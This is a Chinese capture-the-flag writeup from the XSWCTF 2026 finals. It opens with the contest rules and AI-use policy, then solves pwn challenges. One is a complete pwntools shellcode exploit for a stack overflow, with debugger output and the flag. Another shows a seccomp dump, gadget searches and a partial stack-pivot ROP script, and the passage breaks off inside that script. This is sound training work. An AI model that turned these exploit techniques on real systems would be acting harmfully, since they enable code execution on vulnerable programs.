# [个人团队] XSWCTF2026决赛的Writeup（probie）

> **2026年12月13日09:00 ~ 2026年12月13日17:00**
>
> **比赛地址：https://xswctf.candlest.cc/games/4**
>
> **复现地址：https://xswctf.candlest.cc/games/4**

> 团队赛
>
> # XSWCTF 2026 决赛
>
> **29**支队伍已报名
>
> 开始时间
>
> 2026年12月13日上午9点00分
>
> 结束时间
>
> 2026年12月13日下午5点00分
>
> 
>
> 比赛尚未开始
>
> 你已经以队伍 Cat_l0li 成员身份成功报名并通过审核，请在比赛开始后进入比赛页面。
>
> 欢迎来到 XSWCTF 2026 决赛！
>
> 本次比赛由 **中山大学、华南师范大学、暨南大学** 联合举办，旨在检验初赛晋级选手的实战能力，为三校网络安全新锐提供交流竞技平台，挖掘并培养战队优秀新生力量。
>
> 决赛，参上！
>
> **`Hack for fun not for profit.`**
>
> ## 一、赛事概览
>
> - **比赛时间**：北京时间 **2026 年 12 月 13 日 09:00** 至 **17:00**（共 8 小时，中山大学开始时间调整为早上十点，其他学校不变）
> - **比赛形式**：三人组队解题赛
> - **比赛地点**：由各校独立通知，请留意本校负责人及决赛群消息
> - **比赛平台**：[https://xswctf.candlest.cc](https://xswctf.candlest.cc/)
> - **Writeup 提交平台**：[https://wp.s1mh0.cn](https://wp.s1mh0.cn/)
>
> ## 二、参赛资格与分组说明
>
> - 本次决赛**不对外公开报名**，仅面向**初赛筛选晋级的队伍**开放。
> - 晋级队伍须**沿用初赛原队伍与原成员**参赛，禁止私自换人、替考或临时合队。
> - 加入比赛前请确认「个人资料」中已完整填写 **真实姓名 + 学号**，核验不符者不予审核通过。
> - 请选择自己所在学校的分组，并填写管理员下发的邀请码（需人工审核入场）：
>   - **中山大学**
>   - **华南师范大学**
>   - **暨南大学**
>
> > 对应分组邀请码请向所在学校负责人或决赛群管理员获取。
>
> ## 三、赛制与计分
>
> 1. 采用固定分值
> 2. 最终排名按总分确定；同分情况下，越早达到该分值的队伍排名越高。
> 3. 前三支成功解题的队伍可获得基于当前题目分值的加分奖励，比例分别为 **5%、3%、1%**。
> 4. 本次比赛中，同一队伍最多同时开启 **三个** 容器实例。
>
> ## 四、Flag 格式
>
> 比赛中的 Flag 可能是下面几种形式，**它们都是正常的 Flag**：
>
> - `xswctf{...}`
> - `XSWCTF{...}`
> - `flag{...}`
> - `FLAG{...}`
>
> 提交时请整段复制，注意大小写与花括号，不要自行添加空格或换行。
>
> ## 五、全程录屏与 Writeup 提交要求
>
> 1. 全程录屏
>
>    ：
>
>    - 比赛期间须对解题过程进行**全程录屏**；
>    - 为避免视频体积过大影响上传，**建议提前适当调低录制分辨率、帧率与码率**（例如 720p、10–15 fps 左右），在保证屏幕文字清晰可辨的前提下尽量控制文件大小；
>    - 赛后将完整录屏文件上传至网盘（如百度网盘、阿里云盘、夸克网盘等常见网盘），并**将分享链接与提取码写在 Writeup PDF 首页或醒目位置**，确保评审期间链接可正常访问下载。
>
> 2. 提交平台与截止时间
>
>    ：
>
>    - 请在比赛结束后 **1 小时内（18:00 前）** 登录独立 Writeup 平台 **[https://wp.s1mh0.cn](https://wp.s1mh0.cn/)** 提交，**不要在比赛平台提交**，逾期未交视为放弃决赛成绩与评奖资格；
>    - 核验身份需要粘贴 GZCTF「我的队伍」中的队伍 Token（请务必从 **HTTPS** 地址 `https://xswctf.candlest.cc` 复制）。
>
> 3. 文件与内容规范
>
>    ：
>
>    - 每队提交一个 **`.zip`** 压缩包，内含：一份涵盖全部已解题目的 **PDF Writeup**，以及（如使用 AI）对应的**完整 AI 对话记录文件**；支持截止前重复提交，以最后一份有效版本为准；
>    - PDF 中每道题单独成章，标题写明「**题目名称 / 分类 / 最终 Flag**」；
>    - 每题须包含：**分析过程、解题思路、关键操作（Payload / 脚本 / 命令）以及获取 Flag 的即时性截图**（含交互过程或脚本运行输出），仅贴 Flag 或结论视为无效；
>    - 脚本、附件、截图直接放进 PDF 正文即可，无需零散打包。
>
> > **提醒**：赛后提交窗口仅为 **1 小时**，请各位同学在比赛过程中同步做好录屏保存与解题记录，避免最后时刻因整理文档或上传网盘超时。
>
> ## 六、诚信比赛承诺书
>
> 各位同学，你们好！继续比赛我们将认为你已知悉并同意下列事项：
>
> 1. 选手应该只针对特定题目进行合理测试，不应该攻击比赛平台（即本网站）。做题过程中可以合理进行自动化尝试，可以利用题目漏洞解题，但不可以利用比赛平台漏洞、恶意干扰比赛正常运行。
>
> 2. 本比赛为三人组队赛，所有题目都可以独立完成。比赛完全结束前，无论出于何种理由和目的，以下行为均属于作弊行为：
>
>    - 和他人讨论题目相关信息；
>    - 向他人提供题目相关信息；
>    - 使用他人提供或泄露的题目相关信息；
>
>    > **他人**：包括但不限于其他参赛队伍、同学、室友等，但主办方、裁判组及出题人除外。
>    > **题目相关信息**：包括但不限于队伍 Token、题目附件、题目链接、解题提示、解题思路、题目答案等。
>
> 3. 我们给予参赛选手极高的信任，但裁判组有权通过录屏核查、平台日志、流量抓包及其他风控数据判定选手的作弊行为，有权取消作弊选手的参赛资格并予以公示。
>
> 4. 如果参赛选手不确定某个行为是否属于上述作弊行为的例外情况，可以向主办方、裁判组及出题人咨询，不可以直接尝试。
>
> 5. 如果参赛选手发现比赛作弊现象，应该拒绝参与并告知裁判组。
>
> ## 七、比赛规则
>
> 1. 本次比赛为三人组队赛，晋级队伍须以初赛原班人马参赛。
> 2. 禁止不同参赛队伍合作，或者共享 `flag` 字符串、题目提示等任何比赛相关信息。
> 3. 禁止在比赛中妨碍其他选手解题，例如对题目环境进行破坏从而导致他人无法正常作答。
> 4. 禁止对比赛平台本身进行扫描或发送大量无关流量，影响平台正常运行。
> 5. 禁止对提交的 `flag` 进行爆破，平台对提交有速率限制。
> 6. 参赛队伍须在赛后 **1 小时内** 按要求向 `https://wp.s1mh0.cn` 提交完整 Writeup（含全程录屏网盘链接；AI 辅助解题须附完整对话记录，详见下方第八项），不提交或审核不通过者视为放弃决赛成绩。
> 7. 若发现比赛平台存在漏洞，请务必向我们报告。
> 8. 参赛选手如有任何违规行为，将被取消比赛成绩和参赛资格，并可能加入长期禁赛黑名单。
> 9. 比赛主办方有权修改包括赛题、规则等一切事项，比赛解释权归主办方所有。
>
> ------
>
> ## 八、AI 协助分级规则
>
> > 赛题分级会标记在赛题描述中。
>
> 为进一步规范 AI 工具在本次比赛中的使用，兼顾公平性与题目挑战性，组委会沿用初赛 AI 协助分级规则，具体如下：
>
> | 等级 | 允许范围                                   | 禁止行为                                                     |
> | ---- | ------------------------------------------ | ------------------------------------------------------------ |
> | A0   | 全程禁止使用任何 AI 工具                   | 以任何方式借助 AI 参与分析、编写或调试解题相关内容           |
> | A1   | 允许 AI 用于资料查询、概念解释、一般性咨询 | 向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题 |
> | A2   | 允许不受限制地使用各类 AI 工具             | 无额外禁止行为（仍须遵守本次比赛的其他全部规则）             |
>
> 选手须在 Writeup 中说明所使用的 AI 工具及其主要用途（可简要描述），并同时遵守以下要求：
>
> - 解题关键思路必须完整呈现，由选手以清晰、简明的语言自主撰写；
> - **禁止**直接复制粘贴 AI 的原始输出内容或其截图作为解题过程展示；
> - **必须**提供获取到 Flag 的即时性截图，包括必要的交互过程、脚本运行输出等关键信息；
> - 关键解题流程与核心脚本须由选手独立编写，可在此基础上使用 AI 优化文字表述、编写注释等。
>
> ### 使用 AI 的题目需附对话记录
>
> 在 **A1 / A2** 题目中使用了 AI 工具的队伍，提交 Writeup 时须一并附上与 AI 的完整对话记录；以 Claude Code 为例，可用 `/export` 导出会话，或保留 `~/.claude/projects/` 下对应的 `.jsonl` 文件。
>
> 如队伍被认定违反上述 AI 协助分级规则，裁判组有权视情节轻重**取消其部分或全部比赛成绩**，本规则的最终解释权归裁判组所有。
>
> ------
>
> ## 温馨提示
>
> 请统一使用 **HTTPS 地址**（`https://xswctf.candlest.cc`）访问比赛平台，否则一键复制队伍 Token / Flag 等功能可能无法正常使用；建议使用 Chrome / Edge 最新版浏览器。

---



# Challenges



## Pwn



### gift

#### 题目介绍

> **Author:** CVZRun
> **Difficulty:** Normal（一般的简单）
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 送你一份礼物

---

#### 解题过程

##### 1. 查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/gift/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

**分析**

- Linux amd64
- 保护全无
- 注意到这里没有NX，可以考虑使用shellcode

##### 2. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  setvbuf(stdout, 0, 2, 0);
  puts("welcome");
  vuln();
  return 0;
}
```

```c
ssize_t vuln()
{
  _BYTE buf[256]; // [rsp+0h] [rbp-100h] BYREF

  printf("gift: %p\n", buf);
  return read(0, buf, 0x200u);
}
```

**分析**

- 这里的printf()泄露了gift的栈地址
- 这里的read()存在大型栈溢出
- 我们可以在gift处写shellcode，然后再ret2gift执行shellcode
- 注意覆盖rbp

##### 3. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

# r = remote("127.0.0.1", 8080)
r = process(["./pwn"])

elf = ELF("./pwn")
rop = ROP([elf])

gdb.attach(r, """
b *0x401193
""")

r.recvuntil(b"gift: ")
gift_stack_addr = int(r.recvline().decode().strip(), 16)

print("gift_stack_addr", hex(gift_stack_addr))

payload = asm(shellcraft.sh()) # 这个是shellcode，这里用懒人写法了
payload = payload.ljust(0x100, b"a")
payload += p64(0xdeadbeef)
payload += p64(gift_stack_addr)
r.send(payload)

r.interactive()
r.close()
```

##### 4. 调试程序

```assembly
pwndbg> ni
44      in ./nptl/cancellation.c
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
*RAX  0x110
 RBX  0
 RCX  0x7f092cac6a02 (__internal_syscall_cancel+130) ◂— add rsp, 0x18
 RDX  0x200
 RDI  0
 RSI  0x7ffea4b7fe10 ◂— 0x6e69622fb848686a
 R8   0
 R9   0
 R10  0
*R11  0x302
 R12  1
 R13  0x7f092cc85000 (_rtld_global) —▸ 0x7f092cc862e0 ◂— 0
 R14  0x7ffea4b80058 —▸ 0x7ffea4b821a0 ◂— 'COLORFGBG=15;0'
 R15  0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64 
 RBP  0x7ffea4b7ff10 ◂— 0xdeadbeef
 RSP  0x7ffea4b7fdb0 ◂— 0xff00
 RIP  0x7f092cac6a02 (__internal_syscall_cancel+130) ◂— add rsp, 0x18
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
 ► 0x7f092cac6a02 <__internal_syscall_cancel+130>    add    rsp, 0x18     RSP => 0x7ffea4b7fdc8 (0x7ffea4b7fdb0 + 0x18)
   0x7f092cac6a06 <__internal_syscall_cancel+134>    ret                                <__syscall_cancel+13>
    ↓
   0x7f092cac6a1d <__syscall_cancel+13>              pop    rdx              RDX => 0
   0x7f092cac6a1e <__syscall_cancel+14>              pop    rcx              RCX => 0
   0x7f092cac6a1f <__syscall_cancel+15>              cmp    rax, -0x1000     0x110 - -0x1000     EFLAGS => 0x203 [ CF pf af zf sf IF df of ac ]
   0x7f092cac6a25 <__syscall_cancel+21>            ✘ ja     __syscall_cancel+32         <__syscall_cancel+32>
 
   0x7f092cac6a27 <__syscall_cancel+23>              add    rsp, 8           RSP => 0x7ffea4b7fde8 (0x7ffea4b7fde0 + 0x8)
   0x7f092cac6a2b <__syscall_cancel+27>              ret                                <read+22>
    ↓
   0x7f092cb3b496 <read+22>                          add    rsp, 0x18        RSP => 0x7ffea4b7fe08 (0x7ffea4b7fdf0 + 0x18)
   0x7f092cb3b49a <read+26>                          ret                                <vuln+66>
    ↓
   0x401198       <vuln+66>                          nop    
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
38:01c0│+060 0x7ffea4b7ff70 ◂— 1
39:01c8│+068 0x7ffea4b7ff78 —▸ 0x7f092cc85000 (_rtld_global) —▸ 0x7f092cc862e0 ◂— 0
3a:01d0│+070 0x7ffea4b7ff80 —▸ 0x7ffea4b80058 —▸ 0x7ffea4b821a0 ◂— 'COLORFGBG=15;0'
3b:01d8│+078 0x7ffea4b7ff88 —▸ 0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401120 (__do_global_dtors_aux) ◂— endbr64 
3c:01e0│+080 0x7ffea4b7ff90 ◂— 0x32ce8cf0dc060f59
3d:01e8│+088 0x7ffea4b7ff98 ◂— 0x33219cd4fc820f59
3e:01f0│+090 0x7ffea4b7ffa0 ◂— 0x7ffe00000000
3f:01f8│+098 0x7ffea4b7ffa8 ◂— 0
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
 ► 0   0x7f092cac6a02 __internal_syscall_cancel+130
   1   0x7f092cac6a1d __syscall_cancel+13
   2   0x7f092cb3b496 read+22
   3         0x401198 vuln+66
   4   0x7ffea4b7fe10 None
   5   0x7ffea4b80048 None
   6   0x7f092ca5efba __libc_start_call_main+122
   7   0x7f092ca5f0d7 __libc_start_main+135
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> stack
00:0000│ rsp 0x7ffea4b7fdb0 ◂— 0xff00
01:0008│-158 0x7ffea4b7fdb8 ◂— 0
02:0010│-150 0x7ffea4b7fdc0 ◂— 0xff0000000000
03:0018│-148 0x7ffea4b7fdc8 —▸ 0x7f092cac6a1d (__syscall_cancel+13) ◂— pop rdx /* 'ZYH=' */
04:0020│-140 0x7ffea4b7fdd0 {nr} ◂— 0
05:0028│-138 0x7ffea4b7fdd8 ◂— 0
06:0030│-130 0x7ffea4b7fde0 ◂— 0x62696c5f5f004554 /* 'TE' */
07:0038│-128 0x7ffea4b7fde8 —▸ 0x7f092cb3b496 (read+22) ◂— add rsp, 0x18
pwndbg> 
08:0040│-120 0x7ffea4b7fdf0 ◂— 0
09:0048│-118 0x7ffea4b7fdf8 —▸ 0x7f092cc862e0 ◂— 0
0a:0050│-110 0x7ffea4b7fe00 ◂— 2
0b:0058│-108 0x7ffea4b7fe08 —▸ 0x401198 (vuln+66) ◂— nop 
0c:0060│ rsi 0x7ffea4b7fe10 ◂— 0x6e69622fb848686a
0d:0068│-0f8 0x7ffea4b7fe18 ◂— 0xe7894850732f2f2f
0e:0070│-0f0 0x7ffea4b7fe20 ◂— 0x2434810101697268
0f:0078│-0e8 0x7ffea4b7fe28 ◂— 0x6a56f63101010101
pwndbg> 
10:0080│-0e0 0x7ffea4b7fe30 ◂— 0x894856e601485e08
11:0088│-0d8 0x7ffea4b7fe38 ◂— 0x50f583b6ad231e6
12:0090│-0d0 0x7ffea4b7fe40 ◂— 0
... ↓     5 skipped
pwndbg> 
18:00c0│-0a0 0x7ffea4b7fe70 ◂— 0
... ↓     7 skipped
pwndbg> 
20:0100│-060 0x7ffea4b7feb0 ◂— 0
... ↓     7 skipped
pwndbg> 
28:0140│-020 0x7ffea4b7fef0 ◂— 0
... ↓        3 skipped
2c:0160│ rbp 0x7ffea4b7ff10 ◂— 0xdeadbeef # RBP RBP RBP RBP RBP RBP RBP RBP RBP RBP RBP RBP RBP RBP
2d:0168│+008 0x7ffea4b7ff18 —▸ 0x7ffea4b7fe10 ◂— 0x6e69622fb848686a
2e:0170│+010 0x7ffea4b7ff20 —▸ 0x7ffea4b80048 —▸ 0x7ffea4b8219a ◂— 0x4f43006e77702f2e /* './pwn' */
2f:0178│+018 0x7ffea4b7ff28 —▸ 0x7f092ca5efba (__libc_start_call_main+122) ◂— mov edi, eax
```

**分析**

- 栈结构如上

```assembly
pwndbg> c
Continuing.
process 280569 is executing new program: /usr/bin/dash # 这里getshell了
Warning:
Cannot insert breakpoint 1.
Cannot access memory at address 0x401193

Warning: Avoided exploring possible address 0x7ffd11c920f0.
You can explicitly explore it with `vmmap-explore 0x7ffd11c92000`                                                                                                                                                                                                                                                          
Warning: Avoided exploring possible address 0x7f328aa7ad80.
You can explicitly explore it with `vmmap-explore 0x7f328aa7a000`                                                                                                                                                                                                                                                          
Warning: Avoided exploring possible address 0x7f328aa7b830.
You can explicitly explore it with `vmmap-explore 0x7f328aa7b000`                                                                                                                                                                                                                                                          
Warning: Avoided exploring possible address 0x7f328aa94000.
You can explicitly explore it with `vmmap-explore 0x7f328aa94000`                                                                                                                                                                                                                                                          
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
*RAX  0xffffffffffffffda
 RBX  0
*RCX  0
*RDX  0
 RDI  0
*RSI  0
 R8   0
 R9   0
 R10  0
*R11  0
*R12  0
*R13  0
*R14  0
*R15  0
*RBP  0
*RSP  0x7ffd11c920f0 ◂— 0x7ffd11c920f0
*RIP  0x7f328aa7ad80 ◂— 0x7f328aa7ad80
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
 ► 0x7f328aa7ad80    mov    rdi, rsp     RDI => 0x7ffd11c920f0
   0x7f328aa7ad83    call   0x7f328aa7b830              <0x7f328aa7b830>
 
   0x7f328aa7ad88    mov    r12, rax
   0x7f328aa7ad8b    mov    r13, rsp
   0x7f328aa7ad8e    mov    rdx, qword ptr [rsp]
   0x7f328aa7ad92    mov    rsi, rdx
   0x7f328aa7ad95    and    rsp, 0xfffffffffffffff0
   0x7f328aa7ad99    mov    rdi, qword ptr [rip + 0x19260]     RDI, [0x7f328aa94000]
   0x7f328aa7ada0    lea    rcx, [r13 + rdx*8 + 0x10]
   0x7f328aa7ada5    lea    rdx, [r13 + 8]
   0x7f328aa7ada9    xor    ebp, ebp                           EBP => 0
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
<Could not read memory at 0x7ffea4b7ff30>
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
 ► 0   0x7f328aa7ad80 None
   1              0x1 None
   2   0x7ffd11c93feb None
   3              0x0 None
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
```

**分析**

- 可以看到shellcode已经被正常地执行了

##### 5. 具体攻击

```shell
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/gift]
└─$ python exp.py
[+] Opening connection to 127.0.0.1 on port 42361: Done
[*] '/home/kali/Desktop/ctf/pwn/gift/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
[*] Loaded 5 cached gadgets for './pwn'
gift_stack_addr 0x7ffefdb33a90
[*] Switching to interactive mode
$ ls
bin
dev
flag
lib
lib64
pwn
$ cat flag
XSWCTF{32_sh3!!C0dE_0e666f91c95d}
```

---

#### 题目答案

##### 脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("127.0.0.1", 42361)
# r = process(["./pwn"])

elf = ELF("./pwn")
rop = ROP([elf])

# gdb.attach(r, """
# b *0x401193
# """)

r.recvuntil(b"gift: ")
gift_stack_addr = int(r.recvline().decode().strip(), 16)

print("gift_stack_addr", hex(gift_stack_addr))

payload = asm(shellcraft.sh())
payload = payload.ljust(0x100, b"\x00")
payload += p64(0xdeadbeef)
payload += p64(gift_stack_addr)
r.send(payload)

r.interactive()
r.close()
```

##### Flag

```flag
XSWCTF{32_sh3!!C0dE_0e666f91c95d}
```

---

#### 漏洞成因

1.格式化字符串输出变量地址

2.栈溢出

---

#### 漏洞修复

1.慎用格式化字符串输出函数，将printf()改成puts()

2.严格控制输入边界，校验用户输入内容



### SI

#### 题目介绍

> **Author:** CVZRun **Difficulty:** Medium
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A1 受限</summary><strong style="box-sizing: border-box; color: rgb(42, 229, 181);">允许：</strong>允许 AI 用于资料查询、概念解释、一般性咨询、代码辅助生成<br style="box-sizing: border-box;"><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>向 AI 提供题目内容；使用具备 Agent 能力的 AI 工具进行托管式、自动化或半自动化解题</details>
>
> 我们三个原本亲密无间，可后来RSP和RIP越走越近，我渐渐成了多余的那个；等他们并肩走远，我才明白——三个人的舞，还是太难跳了吗？
>
> 程序关闭了execve / execveat，flag与二进制文件在同一目录下，没解出来可以把你的思路体现在wp中

---

#### 解题过程

##### 1. 整合程序

```shell
pwninit --bin pwn --libc ./libc*
```

```shell
pwn_patched
```

##### 2. 查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/SI/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

**分析**

- Linux amd64
- 保护全无

##### 3. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  FILE *v3; // rdi

  if ( !inited_0 )
  {
    inited_0 = 1;
    v3 = stdout;
    setvbuf(stdout, 0, 2, 0);
    sandbox(v3);
    puts("welcome");
  }
  read(0, byte_4048E0, 0x48u);
  puts(byte_4048E0);
  vuln(byte_4048E0);
  return 0;
}
```

```c
ssize_t vuln()
{
  _BYTE buf[16]; // [rsp+0h] [rbp-10h] BYREF

  puts("RIP : RSP... don't leave me behind... not after all the push and pop we've been through!");
  puts("RBP : I was here first! I built this stack frame for you before he ever showed up!");
  return read(0, buf, 0x20u);
}
```

**分析**

- 程序先进行一次初始化，包括初始化符号，std，沙箱，欢迎词等
- `read(0, buf, 0x20u)`处存在小型栈溢出
- `byte_4048E0`是全局变量允许我们输入`0x48=72`个字节
- 我们先看一看沙箱保护后再确定我们的思路

##### 4. 查看沙箱

```shell
seccomp-tools dump ./pwn_patched
```

```shell
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0006
 0005: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0006: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0008
 0007: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0008: 0x15 0x00 0x01 0x00000142  if (A != execveat) goto 0010
 0009: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0010: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

**分析**

- 注意看这里是**不等于**，我一开始看错了，还一直在尝试系统调用，还是因为看到最后出来的结果不允许，重新再看一次才发现不能用系统调用。这里补充一个知识点，不能用系统调用意味着`system`、`one_gadget`、`srop`等这些都用不了，所以我们这里联想到ORW（open、read、write）

##### 5. 确定思路

我们的思路是这样的：

首先，向全局变量写入泄露puts@got的rop，然后通过小型栈溢出进行栈迁移触发rop泄露出puts@got指向的libc的地址，然后再通过libc导出puts@got在libc处的偏移量，进而计算出libc_base

然后，我们通过连续栈迁移执行ORW，输出`flag`

##### 6. 数据搜集

我们先手动搜集一些可能需要的数据

```shell
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ readelf -s libc.so.6 | grep puts      
   235: 0000000000087cc0   550 FUNC    WEAK   DEFAULT   17 puts@@GLIBC_2.2.5
  1466: 0000000000165530  1392 FUNC    GLOBAL DEFAULT   17 putspent@@GLIBC_2.2.5
  2584: 0000000000087cc0   550 FUNC    GLOBAL DEFAULT   17 _IO_puts@@GLIBC_2.2.5
  2643: 0000000000086330   422 FUNC    WEAK   DEFAULT   17 fputs@@GLIBC_2.2.5
  2900: 00000000001581e0   866 FUNC    GLOBAL DEFAULT   17 putsgent@@GLIBC_2.10
                                                                                                 
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ ropper -f pwn --search "pop"          
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop

[INFO] File: pwn
0x000000000040114d: pop rbp; ret; 
0x0000000000401166: pop rdi; ret; 
0x0000000000401168: pop rdx; ret; 

                                                                                                 
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ ropper -f libc.so.6 --search "pop rsi; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rsi; ret;

[INFO] File: libc.so.6
0x0000000000110b7d: pop rsi; ret; 

                                                                                                 
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ ropper -f pwn --search "leave; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: leave; ret;

[INFO] File: pwn
0x000000000040120c: leave; ret;
                             
                             
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ ropper -f pwn --search "ret;"               
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: ret;

[INFO] File: pwn
0x000000000040101a: ret;
```

##### 7. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

# r = remote("127.0.0.1", 40529)
r = process(["./pwn_patched"])

elf = ELF("./pwn_patched")
libc = ELF("./libc.so.6")
rop = ROP([elf])

gdb.attach(r, """
b *0x401206
""")

pop_rdi_ret_elf_addr = rop.find_gadget(["pop rdi", "ret"])[0]
pop_rdx_ret_elf_addr = rop.find_gadget(["pop rdx", "ret"])[0]
leave_ret_elf_addr = rop.find_gadget(["leave", "ret"])[0]

puts_got_elf_addr = elf.got["puts"]
puts_plt_elf_addr = elf.plt["puts"]

main_elf_addr = 0x40120E

puts_G_elf_addr = 0x401279

rop_elf_addr = 0x4048E0

safe_stack_elf_addr = rop_elf_addr + 0x700

